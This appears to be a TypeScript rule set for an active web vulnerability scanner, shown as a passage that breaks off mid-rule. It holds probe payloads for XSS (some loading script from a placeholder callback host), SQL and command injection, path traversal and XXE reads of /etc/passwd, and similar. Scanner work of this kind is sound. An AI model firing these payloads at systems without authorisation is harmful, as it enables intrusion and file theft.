import type { ScannerRule, ScanTransaction, ScanFinding, SendRequestFn } from './index'

function parseUrl(urlStr: string): URL | null {
  try { return new URL(urlStr) } catch { return null }
}

function getParams(urlStr: string): [string, string][] {
  const url = parseUrl(urlStr)
  if (!url) return []
  return Array.from(url.searchParams.entries())
}

function replaceParam(urlStr: string, key: string, value: string): string {
  const url = parseUrl(urlStr)
  if (!url) return urlStr
  url.searchParams.set(key, value)
  return url.toString()
}

async function testParamInjection(
  tx: ScanTransaction,
  sendRequest: SendRequestFn,
  paramName: string,
  payloads: string[],
  detect: (body: string, headers: Record<string, string>, payload: string) => string | null
): Promise<{ payload: string; evidence: string } | null> {
  for (const payload of payloads) {
    const testUrl = replaceParam(tx.url, paramName, payload)
    try {
      const resp = await sendRequest({
        method: tx.method,
        url: testUrl,
        headers: { ...tx.requestHeaders }
      })
      const evidence = detect(resp.body, resp.headers, payload)
      if (evidence) return { payload, evidence }
    } catch { /* skip */ }
  }
  return null
}

function noFinding(): ScanFinding[] { return [] }

// ──────────────────────────────────────────────────────────────
//  REFLECTED XSS
// ──────────────────────────────────────────────────────────────

const reflectedXSS: ScannerRule = {
  id: 'active-reflected-xss',
  name: 'Reflected Cross-Site Scripting (XSS)',
  description: 'Input is reflected in the response without proper encoding, allowing script injection.',
  category: 'Cross-Site Scripting',
  cwe: 'CWE-79',
  severity: 'high',
  confidence: 'firm',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []

    const canary = 'omg' + Math.random().toString(36).substring(2, 8)
    const probes = [
      `${canary}<script>`,
      `${canary}"><img src=x>`,
      `${canary}'onmouseover='`,
      `<${canary}>`
    ]

    for (const [key] of params) {
      for (const probe of probes) {
        const testUrl = replaceParam(tx.url, key, probe)
        try {
          const resp = await sendRequest({ method: tx.method, url: testUrl, headers: { ...tx.requestHeaders } })
          if (resp.body.includes(probe)) {
            const ct = (resp.headers['content-type'] || '').toLowerCase()
            if (ct.includes('html') || ct.includes('xml')) {
              findings.push({
                found: true, severity: 'high', confidence: 'firm',
                evidence: `Parameter "${key}" reflects input unencoded.\nPayload: ${probe}\nFound in response body at content-type: ${ct}`,
                description: `The parameter "${key}" is reflected in the HTML response without encoding. An attacker can inject arbitrary HTML/JavaScript that executes in the victim's browser.`,
                remediation: 'HTML-encode all user input before reflecting it in HTML responses. Use Content-Security-Policy to mitigate impact.',
                affectedUrl: tx.url, parameter: key
              })
              break
            }
          }
        } catch { /* skip */ }
      }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  DOM-BASED XSS
// ──────────────────────────────────────────────────────────────

const domXSS: ScannerRule = {
  id: 'active-dom-xss',
  name: 'DOM-Based Cross-Site Scripting',
  description: 'The page uses dangerous DOM sinks with potentially tainted sources.',
  category: 'Cross-Site Scripting',
  cwe: 'CWE-79',
  severity: 'high',
  confidence: 'tentative',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    try {
      const resp = await sendRequest({ method: 'GET', url: tx.url, headers: tx.requestHeaders })
      const body = resp.body
      const findings: ScanFinding[] = []
      const sinks = [
        { pattern: /\.innerHTML\s*=/, label: 'innerHTML assignment' },
        { pattern: /\.outerHTML\s*=/, label: 'outerHTML assignment' },
        { pattern: /document\.write\s*\(/, label: 'document.write()' },
        { pattern: /document\.writeln\s*\(/, label: 'document.writeln()' },
        { pattern: /eval\s*\(/, label: 'eval()' },
        { pattern: /setTimeout\s*\(\s*[^,)]*(?:location|document|window)/, label: 'setTimeout with tainted input' },
        { pattern: /setInterval\s*\(\s*[^,)]*(?:location|document|window)/, label: 'setInterval with tainted input' },
        { pattern: /\.insertAdjacentHTML\s*\(/, label: 'insertAdjacentHTML()' },
        { pattern: /new\s+Function\s*\(/, label: 'new Function()' }
      ]
      const sources = [
        /location\.hash/,
        /location\.search/,
        /location\.href/,
        /document\.referrer/,
        /document\.URL/,
        /document\.documentURI/,
        /window\.name/,
        /document\.cookie/
      ]
      const hasSources = sources.some(s => s.test(body))
      if (!hasSources) return noFinding()

      for (const sink of sinks) {
        if (sink.pattern.test(body)) {
          findings.push({
            found: true, severity: 'high', confidence: 'tentative',
            evidence: `DOM sink "${sink.label}" found with tainted sources (location.hash/search/href, document.referrer, etc.) present in same page.`,
            description: `The page contains both DOM-based XSS sources (location.hash, etc.) and sinks (${sink.label}). If user-controlled data flows from source to sink, arbitrary JavaScript can execute.`,
            remediation: 'Sanitize all user-controlled data before passing to DOM sinks. Use textContent instead of innerHTML. Use DOMPurify for HTML sanitization.',
            affectedUrl: tx.url
          })
        }
      }
      return findings
    } catch { return noFinding() }
  }
}

// ──────────────────────────────────────────────────────────────
//  BLIND XSS
// ──────────────────────────────────────────────────────────────

const blindXSS: ScannerRule = {
  id: 'active-blind-xss',
  name: 'Blind XSS Payload Injection',
  description: 'Injects blind XSS payloads that trigger when viewed by admins/staff.',
  category: 'Cross-Site Scripting',
  cwe: 'CWE-79',
  severity: 'high',
  confidence: 'tentative',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []
    const canary = 'omgblind' + Math.random().toString(36).substring(2, 8)
    const payloads = [
      `"><img src=x onerror=fetch('https://CALLBACK/${canary}')>`,
      `'><script src=https://CALLBACK/${canary}></script>`,
      `javascript:fetch('https://CALLBACK/${canary}')`
    ]
    for (const [key] of params) {
      for (const payload of payloads) {
        const testUrl = replaceParam(tx.url, key, payload)
        try {
          const resp = await sendRequest({ method: tx.method, url: testUrl, headers: tx.requestHeaders })
          if (resp.statusCode < 500 && resp.statusCode !== 400) {
            findings.push({
              found: true, severity: 'high', confidence: 'tentative',
              evidence: `Blind XSS payload accepted by parameter "${key}".\nPayload: ${payload}\nServer response: ${resp.statusCode}`,
              description: `Parameter "${key}" accepted a blind XSS payload without returning an error. If this input is stored and later displayed to admin users without encoding, the injected script will execute in their context.`,
              remediation: 'HTML-encode all stored user input before rendering. Apply output encoding at the point of display, not at the point of storage.',
              affectedUrl: tx.url, parameter: key
            })
            break
          }
        } catch { /* skip */ }
      }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  SQL INJECTION (error-based + time-based)
// ──────────────────────────────────────────────────────────────

const sqlErrors = [
  /you have an error in your sql syntax/i,
  /unclosed quotation mark/i,
  /quoted string not properly terminated/i,
  /ORA-\d{4,5}/,
  /PG::SyntaxError/i,
  /pg_query\(\)/i,
  /sqlite3\.OperationalError/i,
  /SQLSTATE\[\w+\]/,
  /mysql_fetch|mysql_num_rows|mysql_query/i,
  /Microsoft OLE DB Provider for SQL Server/i,
  /\[Microsoft\]\[ODBC/i,
  /near ".*": syntax error/i,
  /SQL command not properly ended/i,
  /unterminated string literal/i,
  /ERROR:\s+syntax error at or near/i,
  /pg_prepare\(\)/i,
  /valid MySQL result/i,
  /mysql_connect\(\)/i
]

const sqlInjection: ScannerRule = {
  id: 'active-sqli',
  name: 'SQL Injection',
  description: 'The application may be vulnerable to SQL injection via user-controlled parameters.',
  category: 'SQL Injection',
  cwe: 'CWE-89',
  severity: 'critical',
  confidence: 'firm',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []

    const payloads = ["'", "''", "' OR '1'='1", "1 OR 1=1--", "' UNION SELECT NULL--", "1; SELECT 1"]

    for (const [key] of params) {
      const result = await testParamInjection(tx, sendRequest, key, payloads, (body) => {
        for (const pattern of sqlErrors) {
          const match = pattern.exec(body)
          if (match) return `SQL error pattern matched: ${match[0]}`
        }
        return null
      })

      if (result) {
        findings.push({
          found: true, severity: 'critical', confidence: 'firm',
          evidence: `Parameter "${key}" triggered SQL error.\nPayload: ${result.payload}\n${result.evidence}`,
          description: `The parameter "${key}" appears vulnerable to SQL injection. The server returned a database error when given SQL metacharacters.`,
          remediation: 'Use parameterized queries (prepared statements) for all database operations. Never concatenate user input into SQL strings.',
          affectedUrl: tx.url, parameter: key
        })
      }

      try {
        const baseResp = await sendRequest({ method: tx.method, url: tx.url, headers: tx.requestHeaders })
        const baseDuration = baseResp.duration
        const sleepPayloads = ["' OR SLEEP(3)--", "1; WAITFOR DELAY '0:0:3'--", "' || pg_sleep(3)--"]
        for (const payload of sleepPayloads) {
          const testUrl = replaceParam(tx.url, key, payload)
          const resp = await sendRequest({ method: tx.method, url: testUrl, headers: tx.requestHeaders })
          if (resp.duration > baseDuration + 2500) {
            findings.push({
              found: true, severity: 'critical', confidence: 'tentative',
              evidence: `Parameter "${key}" time-based SQLi.\nPayload: ${payload}\nBase: ${baseDuration}ms, Test: ${resp.duration}ms`,
              description: `The parameter "${key}" may be vulnerable to time-based blind SQL injection. The server responded significantly slower when given a time-delay payload.`,
              remediation: 'Use parameterized queries for all database operations.',
              affectedUrl: tx.url, parameter: key
            })
            break
          }
        }
      } catch { /* skip */ }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  ERROR-BASED SQL INJECTION (more DB-specific)
// ──────────────────────────────────────────────────────────────

const errorBasedSQLi: ScannerRule = {
  id: 'active-sqli-error-based',
  name: 'Error-Based SQL Injection (Database-Specific)',
  description: 'Provokes database-specific error messages to confirm SQLi and identify the DBMS.',
  category: 'SQL Injection',
  cwe: 'CWE-89',
  severity: 'critical',
  confidence: 'firm',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []

    const dbProbes = [
      { payload: "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT VERSION()))) --", db: 'MySQL', pattern: /XPATH syntax error|EXTRACTVALUE/i },
      { payload: "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT VERSION())),1) --", db: 'MySQL', pattern: /XPATH syntax error|UPDATEXML/i },
      { payload: "' AND 1=CONVERT(int,(SELECT @@VERSION)) --", db: 'MSSQL', pattern: /Conversion failed|nvarchar value/i },
      { payload: "' AND 1=CAST((SELECT VERSION()) AS int) --", db: 'PostgreSQL', pattern: /invalid input syntax for (?:type )?integer/i },
      { payload: "' UNION SELECT sql FROM sqlite_master --", db: 'SQLite', pattern: /CREATE TABLE|sqlite/i },
      { payload: "' AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT USER FROM DUAL)) --", db: 'Oracle', pattern: /ORA-\d{5}/i }
    ]

    for (const [key] of params) {
      for (const probe of dbProbes) {
        const testUrl = replaceParam(tx.url, key, probe.payload)
        try {
          const resp = await sendRequest({ method: tx.method, url: testUrl, headers: tx.requestHeaders })
          if (probe.pattern.test(resp.body)) {
            findings.push({
              found: true, severity: 'critical', confidence: 'firm',
              evidence: `Parameter "${key}" — ${probe.db} error-based SQLi confirmed.\nPayload: ${probe.payload}\nMatched: ${probe.pattern}`,
              description: `Parameter "${key}" is vulnerable to error-based SQL injection. The ${probe.db} database returned a diagnostic error, confirming query manipulation.`,
              remediation: 'Use parameterized queries. Suppress detailed database errors in production.',
              affectedUrl: tx.url, parameter: key
            })
            break
          }
        } catch { /* skip */ }
      }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  STACKED QUERIES SQL INJECTION
// ──────────────────────────────────────────────────────────────

const stackedSQLi: ScannerRule = {
  id: 'active-sqli-stacked',
  name: 'Stacked Queries SQL Injection',
  description: 'Tests whether the backend supports multiple SQL statements via semicolons.',
  category: 'SQL Injection',
  cwe: 'CWE-89',
  severity: 'critical',
  confidence: 'tentative',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []

    for (const [key] of params) {
      try {
        const baseResp = await sendRequest({ method: tx.method, url: tx.url, headers: tx.requestHeaders })
        const sleepUrl = replaceParam(tx.url, key, "1; WAITFOR DELAY '0:0:3' --")
        const testResp = await sendRequest({ method: tx.method, url: sleepUrl, headers: tx.requestHeaders })
        if (testResp.duration > baseResp.duration + 2500) {
          findings.push({
            found: true, severity: 'critical', confidence: 'tentative',
            evidence: `Parameter "${key}" stacked query detected.\nBase: ${baseResp.duration}ms, With WAITFOR: ${testResp.duration}ms`,
            description: `Parameter "${key}" supports stacked SQL queries. This allows executing arbitrary SQL statements including INSERT/UPDATE/DELETE and stored procedures.`,
            remediation: 'Use parameterized queries. Disable multi-statement execution if the database driver supports it.',
            affectedUrl: tx.url, parameter: key
          })
        }
      } catch { /* skip */ }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  NOSQL INJECTION
// ──────────────────────────────────────────────────────────────

const noSQLInjection: ScannerRule = {
  id: 'active-nosqli',
  name: 'NoSQL Injection',
  description: 'The application may be vulnerable to NoSQL injection (MongoDB operators).',
  category: 'NoSQL Injection',
  cwe: 'CWE-943',
  severity: 'high',
  confidence: 'tentative',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []

    for (const [key] of params) {
      try {
        const baseResp = await sendRequest({ method: tx.method, url: tx.url, headers: tx.requestHeaders })
        const probes = [
          { payload: '{"$gt":""}', label: '$gt operator' },
          { payload: '{"$ne":"invalid"}', label: '$ne operator' },
          { payload: '{"$regex":".*"}', label: '$regex operator' },
          { payload: "[$ne]=1", label: '$ne array syntax' },
          { payload: '{"$where":"1==1"}', label: '$where operator' }
        ]
        for (const probe of probes) {
          const testUrl = replaceParam(tx.url, key, probe.payload)
          const resp = await sendRequest({ method: tx.method, url: testUrl, headers: tx.requestHeaders })
          const sizeDiff = Math.abs(resp.body.length - baseResp.body.length)
          if (resp.statusCode !== baseResp.statusCode || (sizeDiff > 100 && resp.statusCode === 200)) {
            findings.push({
              found: true, severity: 'high', confidence: 'tentative',
              evidence: `Parameter "${key}" responded differently to ${probe.label}.\nPayload: ${probe.payload}\nBase: ${baseResp.statusCode}/${baseResp.body.length}B, Test: ${resp.statusCode}/${resp.body.length}B`,
              description: `Parameter "${key}" may be vulnerable to NoSQL injection via MongoDB ${probe.label}. The response differed when given NoSQL operators.`,
              remediation: 'Sanitize all user input before using in NoSQL queries. Use strict input validation. Avoid passing raw user input as query objects.',
              affectedUrl: tx.url, parameter: key
            })
            break
          }
        }
      } catch { /* skip */ }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  COMMAND INJECTION
// ──────────────────────────────────────────────────────────────

const commandInjection: ScannerRule = {
  id: 'active-cmdi',
  name: 'OS Command Injection',
  description: 'The application may execute OS commands with user-controlled input.',
  category: 'Command Injection',
  cwe: 'CWE-78',
  severity: 'critical',
  confidence: 'firm',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []

    const canary = 'omega' + Math.random().toString(36).substring(2, 8)
    const payloads = [
      { payload: `; echo ${canary}`, detect: canary },
      { payload: `| echo ${canary}`, detect: canary },
      { payload: `\`echo ${canary}\``, detect: canary },
      { payload: `$(echo ${canary})`, detect: canary },
      { payload: `& echo ${canary}`, detect: canary },
      { payload: `\necho ${canary}\n`, detect: canary }
    ]

    for (const [key] of params) {
      for (const { payload, detect } of payloads) {
        const testUrl = replaceParam(tx.url, key, payload)
        try {
          const resp = await sendRequest({ method: tx.method, url: testUrl, headers: tx.requestHeaders })
          if (resp.body.includes(detect)) {
            findings.push({
              found: true, severity: 'critical', confidence: 'firm',
              evidence: `Parameter "${key}" reflects command output.\nPayload: ${payload}\nCanary "${detect}" found in response.`,
              description: `The parameter "${key}" is vulnerable to OS command injection. The injected echo command output appears in the response.`,
              remediation: 'Avoid passing user input to OS commands. If unavoidable, use strict allowlists and proper escaping.',
              affectedUrl: tx.url, parameter: key
            })
            break
          }
        } catch { /* skip */ }
      }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  PATH TRAVERSAL
// ──────────────────────────────────────────────────────────────

const pathTraversal: ScannerRule = {
  id: 'active-path-traversal',
  name: 'Path Traversal',
  description: 'The application may allow reading files outside the intended directory.',
  category: 'Path Traversal',
  cwe: 'CWE-22',
  severity: 'high',
  confidence: 'firm',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []

    const traversalPayloads = [
      { payload: '../../../etc/passwd', indicator: 'root:' },
      { payload: '..\\..\\..\\windows\\win.ini', indicator: '[fonts]' },
      { payload: '....//....//....//etc/passwd', indicator: 'root:' },
      { payload: '..%2F..%2F..%2Fetc%2Fpasswd', indicator: 'root:' },
      { payload: '..%252f..%252f..%252fetc%252fpasswd', indicator: 'root:' },
      { payload: '..%c0%af..%c0%af..%c0%afetc/passwd', indicator: 'root:' },
      { payload: '/etc/passwd%00.jpg', indicator: 'root:' }
    ]

    for (const [key] of params) {
      for (const { payload, indicator } of traversalPayloads) {
        const testUrl = replaceParam(tx.url, key, payload)
        try {
          const resp = await sendRequest({ method: tx.method, url: testUrl, headers: tx.requestHeaders })
          if (resp.body.includes(indicator)) {
            findings.push({
              found: true, severity: 'high', confidence: 'firm',
              evidence: `Parameter "${key}" path traversal.\nPayload: ${payload}\nIndicator "${indicator}" found in response.`,
              description: `Parameter "${key}" is vulnerable to path traversal. The server returned the contents of a system file.`,
              remediation: 'Validate and sanitize file path input. Resolve the canonical path and verify it is within the intended directory.',
              affectedUrl: tx.url, parameter: key
            })
            break
          }
        } catch { /* skip */ }
      }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  OPEN REDIRECT (enhanced)
// ──────────────────────────────────────────────────────────────

const openRedirect: ScannerRule = {
  id: 'active-open-redirect',
  name: 'Open Redirect',
  description: 'The application redirects to user-controlled URLs without validation.',
  category: 'Open Redirect',
  cwe: 'CWE-601',
  severity: 'medium',
  confidence: 'firm',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []

    const redirectParams = ['url', 'redirect', 'redirect_url', 'redirect_uri', 'return', 'return_url', 'returnTo',
      'next', 'goto', 'target', 'destination', 'dest', 'rurl', 'continue', 'forward', 'out', 'link', 'ref',
      'callback', 'redir', 'return_to', 'ReturnUrl', 'RelayState']

    const payloads = [
      'https://evil.example.com/phish',
      '//evil.example.com/phish',
      '/\\evil.example.com/phish',
      'https:evil.example.com/phish',
      '////evil.example.com/phish'
    ]

    for (const [key] of params) {
      if (!redirectParams.some(rp => key.toLowerCase().includes(rp.toLowerCase()))) continue

      for (const payload of payloads) {
        const testUrl = replaceParam(tx.url, key, payload)
        try {
          const resp = await sendRequest({ method: tx.method, url: testUrl, headers: tx.requestHeaders })
          const location = resp.headers['location'] || ''
          if (location.includes('evil.example.com')) {
            findings.push({
              found: true, severity: 'medium', confidence: 'firm',
              evidence: `Parameter "${key}" causes redirect.\nPayload: ${payload}\nLocation: ${location}`,
              description: `Parameter "${key}" controls the redirect destination without validation. An attacker can craft a link that redirects the user to a malicious site.`,
              remediation: 'Validate redirect targets against an allowlist. Avoid using user input directly in redirect URLs.',
              affectedUrl: tx.url, parameter: key
            })
            break
          }
        } catch { /* skip */ }
      }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  SSRF
// ──────────────────────────────────────────────────────────────

const ssrf: ScannerRule = {
  id: 'active-ssrf',
  name: 'Server-Side Request Forgery (SSRF)',
  description: 'The application may make server-side requests to user-controlled URLs.',
  category: 'SSRF',
  cwe: 'CWE-918',
  severity: 'high',
  confidence: 'tentative',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []

    const urlParamNames = ['url', 'uri', 'path', 'src', 'source', 'href', 'link', 'fetch', 'load', 'proxy', 'page',
      'feed', 'host', 'site', 'domain', 'callback', 'api', 'endpoint', 'service']

    for (const [key] of params) {
      if (!urlParamNames.some(up => key.toLowerCase().includes(up.toLowerCase()))) continue

      const internalTargets = ['http://127.0.0.1/', 'http://localhost/', 'http://[::1]/', 'http://0.0.0.0/']
      for (const target of internalTargets) {
        try {
          const baseResp = await sendRequest({ method: tx.method, url: tx.url, headers: tx.requestHeaders })
          const testUrl = replaceParam(tx.url, key, target)
          const testResp = await sendRequest({ method: tx.method, url: testUrl, headers: tx.requestHeaders })

          const baseLenDiff = Math.abs(testResp.body.length - baseResp.body.length)
          if (testResp.statusCode !== baseResp.statusCode || baseLenDiff > 100) {
            findings.push({
              found: true, severity: 'high', confidence: 'tentative',
              evidence: `Parameter "${key}" may trigger SSRF.\nPayload: ${target}\nOriginal: ${baseResp.statusCode}/${baseResp.body.length}B, Test: ${testResp.statusCode}/${testResp.body.length}B`,
              description: `Parameter "${key}" may be vulnerable to SSRF. The server returned a different response when given an internal IP address.`,
              remediation: 'Validate and sanitize URL inputs. Block internal/private IP ranges. Disable unnecessary URL schemes.',
              affectedUrl: tx.url, parameter: key
            })
            break
          }
        } catch { /* skip */ }
      }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  XXE
// ──────────────────────────────────────────────────────────────

const xxe: ScannerRule = {
  id: 'active-xxe',
  name: 'XML External Entity (XXE) Injection',
  description: 'The application may process external entities in XML input.',
  category: 'XXE',
  cwe: 'CWE-611',
  severity: 'high',
  confidence: 'firm',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const ct = (tx.requestContentType || '').toLowerCase()
    if (!ct.includes('xml')) return noFinding()
    if (!tx.requestBody) return noFinding()
    const findings: ScanFinding[] = []

    const xxePayloads = [
      { payload: '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', indicator: 'root:' },
      { payload: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root>&xxe;</root>', indicator: '[fonts]' }
    ]

    for (const { payload, indicator } of xxePayloads) {
      try {
        const resp = await sendRequest({
          method: tx.method, url: tx.url,
          headers: { ...tx.requestHeaders, 'content-type': 'application/xml' },
          body: payload
        })
        if (resp.body.includes(indicator)) {
          findings.push({
            found: true, severity: 'high', confidence: 'firm',
            evidence: `XXE payload succeeded. Indicator "${indicator}" found in response.`,
            description: 'The XML parser processes external entities. An attacker can read local files, perform SSRF, or cause denial of service.',
            remediation: 'Disable external entity processing in the XML parser. Use JSON where possible.',
            affectedUrl: tx.url
          })
          break
        }
      } catch { /* skip */ }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  SSTI
// ──────────────────────────────────────────────────────────────

const ssti: ScannerRule = {
  id: 'active-ssti',
  name: 'Server-Side Template Injection (SSTI)',
  description: 'User input may be evaluated in a server-side template engine.',
  category: 'Template Injection',
  cwe: 'CWE-1336',
  severity: 'critical',
  confidence: 'firm',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []

    const probes = [
      { payload: '{{7*7}}', result: '49' },
      { payload: '${7*7}', result: '49' },
      { payload: '<%= 7*7 %>', result: '49' },
      { payload: '#{7*7}', result: '49' },
      { payload: '{7*7}', result: '49' },
      { payload: "{{7*'7'}}", result: '7777777' }
    ]

    for (const [key] of params) {
      for (const { payload, result } of probes) {
        const testUrl = replaceParam(tx.url, key, payload)
        try {
          const resp = await sendRequest({ method: tx.method, url: testUrl, headers: tx.requestHeaders })
          if (resp.body.includes(result) && !tx.url.includes(result)) {
            findings.push({
              found: true, severity: 'critical', confidence: 'firm',
              evidence: `Parameter "${key}" SSTI detected.\nPayload: ${payload}\nResult "${result}" found in response.`,
              description: `Parameter "${key}" is vulnerable to SSTI. The template expression was evaluated by the server, confirming code execution.`,
              remediation: "Never pass user input directly into template strings. Use the template engine's proper variable substitution.",
              affectedUrl: tx.url, parameter: key
            })
            break
          }
        } catch { /* skip */ }
      }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  LDAP INJECTION
// ──────────────────────────────────────────────────────────────

const ldapInjection: ScannerRule = {
  id: 'active-ldap-injection',
  name: 'LDAP Injection',
  description: 'The application may be vulnerable to LDAP filter injection.',
  category: 'Injection',
  cwe: 'CWE-90',
  severity: 'high',
  confidence: 'tentative',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []

    const payloads = ['*', '*)(&', '*()|%26', 'admin*)(cn=*))(|(cn=*', '*))(|(objectClass=*']
    const errorPatterns = [/LDAP|ldap_search|ldap_bind|javax\.naming/i, /InvalidNameException|NamingException/i]

    for (const [key] of params) {
      try {
        const baseResp = await sendRequest({ method: tx.method, url: tx.url, headers: tx.requestHeaders })
        for (const payload of payloads) {
          const testUrl = replaceParam(tx.url, key, payload)
          const resp = await sendRequest({ method: tx.method, url: testUrl, headers: tx.requestHeaders })
          for (const pattern of errorPatterns) {
            if (pattern.test(resp.body) && !pattern.test(baseResp.body)) {
              findings.push({
                found: true, severity: 'high', confidence: 'tentative',
                evidence: `Parameter "${key}" triggered LDAP error.\nPayload: ${payload}`,
                description: `Parameter "${key}" may be vulnerable to LDAP injection. LDAP-related error messages appeared in the response.`,
                remediation: 'Escape LDAP special characters in user input. Use parameterized LDAP queries.',
                affectedUrl: tx.url, parameter: key
              })
              break
            }
          }
        }
      } catch { /* skip */ }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  XML INJECTION
// ──────────────────────────────────────────────────────────────

const xmlInjection: ScannerRule = {
  id: 'active-xml-injection',
  name: 'XML Injection',
  description: 'User input is incorporated into XML without encoding, allowing node injection.',
  category: 'Injection',
  cwe: 'CWE-91',
  severity: 'medium',
  confidence: 'firm',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []

    const canary = 'omgxml' + Math.random().toString(36).substring(2, 6)
    const payloads = [
      `<${canary}>injected</${canary}>`,
      `" /><${canary}>`,
      `]]><${canary}>`
    ]

    for (const [key] of params) {
      for (const payload of payloads) {
        const testUrl = replaceParam(tx.url, key, payload)
        try {
          const resp = await sendRequest({ method: tx.method, url: testUrl, headers: tx.requestHeaders })
          if (resp.body.includes(`<${canary}>`)) {
            findings.push({
              found: true, severity: 'medium', confidence: 'firm',
              evidence: `Parameter "${key}" reflects XML tags.\nPayload: ${payload}\nTag <${canary}> found in response.`,
              description: `Parameter "${key}" allows injecting XML nodes. An attacker can modify the XML document structure.`,
              remediation: 'XML-encode all user input (<, >, &, ", \') before incorporating into XML documents.',
              affectedUrl: tx.url, parameter: key
            })
            break
          }
        } catch { /* skip */ }
      }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  CRLF / HEADER INJECTION
// ──────────────────────────────────────────────────────────────

const crlfInjection: ScannerRule = {
  id: 'active-crlf-injection',
  name: 'HTTP Header Injection (CRLF)',
  description: 'User input can inject CRLF sequences into HTTP response headers.',
  category: 'Injection',
  cwe: 'CWE-113',
  severity: 'high',
  confidence: 'firm',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const params = getParams(tx.url)
    if (params.length === 0) return noFinding()
    const findings: ScanFinding[] = []

    const canary = 'OmegaCRLF' + Math.random().toString(36).substring(2, 6)
    const payloads = [
      `%0d%0aX-Injected: ${canary}`,
      `%0aX-Injected: ${canary}`,
      `\r\nX-Injected: ${canary}`
    ]

    for (const [key] of params) {
      for (const payload of payloads) {
        const testUrl = replaceParam(tx.url, key, payload)
        try {
          const resp = await sendRequest({ method: tx.method, url: testUrl, headers: tx.requestHeaders })
          const injectedHeader = resp.headers['x-injected']
          if (injectedHeader && injectedHeader.includes(canary)) {
            findings.push({
              found: true, severity: 'high', confidence: 'firm',
              evidence: `Parameter "${key}" CRLF injection confirmed.\nPayload: ${payload}\nInjected header: X-Injected: ${injectedHeader}`,
              description: `Parameter "${key}" is vulnerable to CRLF injection. An attacker can inject arbitrary response headers, enabling session fixation, XSS via Set-Cookie, or cache poisoning.`,
              remediation: 'Strip or encode CR (\\r) and LF (\\n) characters from all user input used in HTTP headers.',
              affectedUrl: tx.url, parameter: key
            })
            break
          }
        } catch { /* skip */ }
      }
    }
    return findings
  }
}

// ──────────────────────────────────────────────────────────────
//  HOST HEADER INJECTION
// ──────────────────────────────────────────────────────────────

const hostHeaderInjection: ScannerRule = {
  id: 'active-host-header-injection',
  name: 'Host Header Injection',
  description: 'The application trusts the Host header for generating URLs or routing.',
  category: 'Injection',
  cwe: 'CWE-644',
  severity: 'medium',
  confidence: 'tentative',
  type: 'active',
  async check(tx, sendRequest) {
    if (!sendRequest) return noFinding()
    const findings: ScanFinding[] = []
    const evilHost = 'evil.example.com'

    const tests = [
      { header: 'Host', value: evilHost },
      { header: 'X-Forwarded-Host', value: evilHost },
      { header: 'X-Forwarded-For', value: '127.0.0.1' }
    ]

    for (const test of tests) {
      try {
        const headers = { ...tx.requestHeaders, [test.header]: test.value }
        const resp = await sendRequest({ method: tx.method, url: tx.url, headers })
        if (resp.body.includes(evilHost) && test.header !== 'X-Forwarded-For') {
          findings.push({
            found: true, severity: 'medium', confidence: 'tentative',
            evidence: `Injected ${test.header}: ${test.value}\n"${evilHost}" reflected in response body.`,
